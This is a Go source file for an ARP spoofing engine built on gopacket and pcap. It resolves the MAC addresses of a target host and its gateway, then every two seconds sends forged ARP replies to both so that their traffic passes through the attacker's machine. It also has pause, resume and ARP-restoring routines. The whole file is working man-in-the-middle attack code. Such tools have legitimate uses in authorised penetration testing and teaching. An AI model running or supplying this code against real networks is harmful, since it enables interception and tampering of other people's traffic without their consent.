package spoofer

import (
	"fmt"
	"log"
	"net"
	"sync"
	"time"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
	"github.com/google/gopacket/pcap"
)

// Engine manages the ARP spoofing lifecycle.
type Engine struct {
	InterfaceName string
	TargetIP      net.IP
	GatewayIP     net.IP
	TargetMAC     net.HardwareAddr
	GatewayMAC    net.HardwareAddr
	HostMAC       net.HardwareAddr

	mu        sync.RWMutex // Guards paused + TargetMAC/GatewayMAC
	paused    bool
	handle    *pcap.Handle
	stopChan  chan struct{}
	isRunning bool
}

// NewEngine initializes the spoofing engine by resolving MAC addresses.
func NewEngine(targetIPStr, gatewayIPStr, interfaceName string) (*Engine, error) {
	targetIP := net.ParseIP(targetIPStr)
	gatewayIP := net.ParseIP(gatewayIPStr)
	if targetIP == nil || gatewayIP == nil {
		return nil, fmt.Errorf("invalid IP addresses")
	}

	// Get Host MAC
	iface, err := net.InterfaceByName(interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to get interface: %v", err)
	}

	// Resolve Target MAC
	fmt.Printf("Resolving Target MAC (%s)...\n", targetIPStr)
	targetMAC, err := GetMAC(targetIPStr, interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to resolve target MAC: %v", err)
	}
	fmt.Printf("Target MAC: %s\n", targetMAC)

	// Resolve Gateway MAC
	fmt.Printf("Resolving Gateway MAC (%s)...\n", gatewayIPStr)
	gatewayMAC, err := GetMAC(gatewayIPStr, interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to resolve gateway MAC: %v", err)
	}
	fmt.Printf("Gateway MAC: %s\n", gatewayMAC)

	return &Engine{
		InterfaceName: interfaceName,
		TargetIP:      targetIP,
		GatewayIP:     gatewayIP,
		TargetMAC:     targetMAC,
		GatewayMAC:    gatewayMAC,
		HostMAC:       iface.HardwareAddr,
		stopChan:      make(chan struct{}),
	}, nil
}

// Start begins the ARP spoofing loop in a background goroutine.
func (e *Engine) Start() error {
	var err error
	e.handle, err = pcap.OpenLive(e.InterfaceName, 65536, true, pcap.BlockForever)
	if err != nil {
		return fmt.Errorf("failed to open pcap handle: %v", err)
	}
	
	e.isRunning = true
	go e.spoofLoop()
	return nil
}

// Stop halts the spoofing loop and sends corrective ARP packets.
func (e *Engine) Stop() {
	if !e.isRunning {
		return
	}
	close(e.stopChan)
	e.isRunning = false

	// Allow the loop to exit
	time.Sleep(100 * time.Millisecond)

	e.cleanup()
	if e.handle != nil {
		e.handle.Close()
	}
}

func (e *Engine) spoofLoop() {
	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-e.stopChan:
			return
		case <-ticker.C:
			if e.IsPaused() {
				continue
			}
			if err := e.sendSpoofPackets(); err != nil {
				log.Printf("Error sending spoof packets: %v", err)
			}
		}
	}
}

// Pause suspends spoof packet emission (e.g. target confirmed offline).
// The loop keeps running so Resume takes effect immediately.
func (e *Engine) Pause() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if !e.paused {
		e.paused = true
		log.Println("Spoofer paused (target offline)")
	}
}

// Resume re-enables spoof packet emission.
func (e *Engine) Resume() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.paused {
		e.paused = false
		log.Println("Spoofer resumed (target back online)")
	}
}

// IsPaused reports whether spoof emission is currently suspended.
func (e *Engine) IsPaused() bool {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.paused
}

// UpdateTargetMAC replaces the cached target MAC (e.g. after the target
// reconnects with a different NIC / DHCP lease reuses the IP).
// Nil is ignored.
func (e *Engine) UpdateTargetMAC(mac net.HardwareAddr) {
	if mac == nil {
		return
	}
	e.mu.Lock()
	defer e.mu.Unlock()
	e.TargetMAC = mac
}

// Snapshot of the cached target MAC (locked read for cross-goroutine use).
func (e *Engine) GetTargetMAC() net.HardwareAddr {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.TargetMAC
}

// HealGateway restores the gateway's legitimate ARP mapping for the target
// (cached real TargetMAC -> TargetIP) with a short corrective burst.
// Called once when the target is declared offline so the poisoned gateway
// stops delivering the dead target's downlink to us immediately instead of
// waiting for its ARP entry to age out. No-op when the engine was never
// started (no pcap handle).
func (e *Engine) HealGateway() {
	e.mu.RLock()
	targetMAC := e.TargetMAC
	targetIP := e.TargetIP
	gatewayMAC := e.GatewayMAC
	gatewayIP := e.GatewayIP
	handle := e.handle
	e.mu.RUnlock()

	if handle == nil || targetMAC == nil || gatewayMAC == nil ||
		targetIP == nil || gatewayIP == nil {
		return
	}
	log.Printf("Healing gateway ARP for %s", targetIP)
	for i := 0; i < 3; i++ {
		if err := e.sendARP(targetMAC, targetIP, gatewayMAC, gatewayIP); err != nil {
			log.Printf("Gateway heal failed: %v", err)
			return
		}
		time.Sleep(100 * time.Millisecond)
	}
}

func (e *Engine) sendSpoofPackets() error {
	e.mu.RLock()
	hostMAC := e.HostMAC
	gatewayIP := e.GatewayIP
	targetMAC := e.TargetMAC
	targetIP := e.TargetIP
	gatewayMAC := e.GatewayMAC
	e.mu.RUnlock()

	// Tell Target that WE are the Gateway
	// SrcMAC: Host, SrcIP: Gateway -> DstMAC: Target
	if err := e.sendARP(hostMAC, gatewayIP, targetMAC, targetIP); err != nil {
		return err
	}

	// Tell Gateway that WE are the Target
	// SrcMAC: Host, SrcIP: Target -> DstMAC: Gateway
	if err := e.sendARP(hostMAC, targetIP, gatewayMAC, gatewayIP); err != nil {
		return err
	}
	return nil
}

func (e *Engine) cleanup() {
	log.Println("Restoring network (Unspoofing)...")
	e.mu.RLock()
	targetMAC := e.TargetMAC
	gatewayMAC := e.GatewayMAC
	targetIP := e.TargetIP
	gatewayIP := e.GatewayIP
	e.mu.RUnlock()
	// Tell Target the REAL Gateway MAC
	for i := 0; i < 3; i++ {
		_ = e.sendARP(gatewayMAC, gatewayIP, targetMAC, targetIP)
		_ = e.sendARP(targetMAC, targetIP, gatewayMAC, gatewayIP)
		time.Sleep(100 * time.Millisecond)
	}
}

func (e *Engine) sendARP(srcMAC net.HardwareAddr, srcIP net.IP, dstMAC net.HardwareAddr, dstIP net.IP) error {
	eth := layers.Ethernet{
		SrcMAC:       srcMAC,
		DstMAC:       dstMAC,
		EthernetType: layers.EthernetTypeARP,
	}
	arp := layers.ARP{
		AddrType:          layers.LinkTypeEthernet,
		Protocol:          layers.EthernetTypeIPv4,
		HwAddressSize:     6,
		ProtAddressSize:   4,
		Operation:         layers.ARPReply,
		SourceHwAddress:   []byte(srcMAC),
		SourceProtAddress: []byte(srcIP.To4()),
		DstHwAddress:      []byte(dstMAC),
		DstProtAddress:    []byte(dstIP.To4()),
	}

	buf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{FixLengths: true, ComputeChecksums: true}
	if err := gopacket.SerializeLayers(buf, opts, &eth, &arp); err != nil {
		return err
	}
	return e.handle.WritePacketData(buf.Bytes())
}

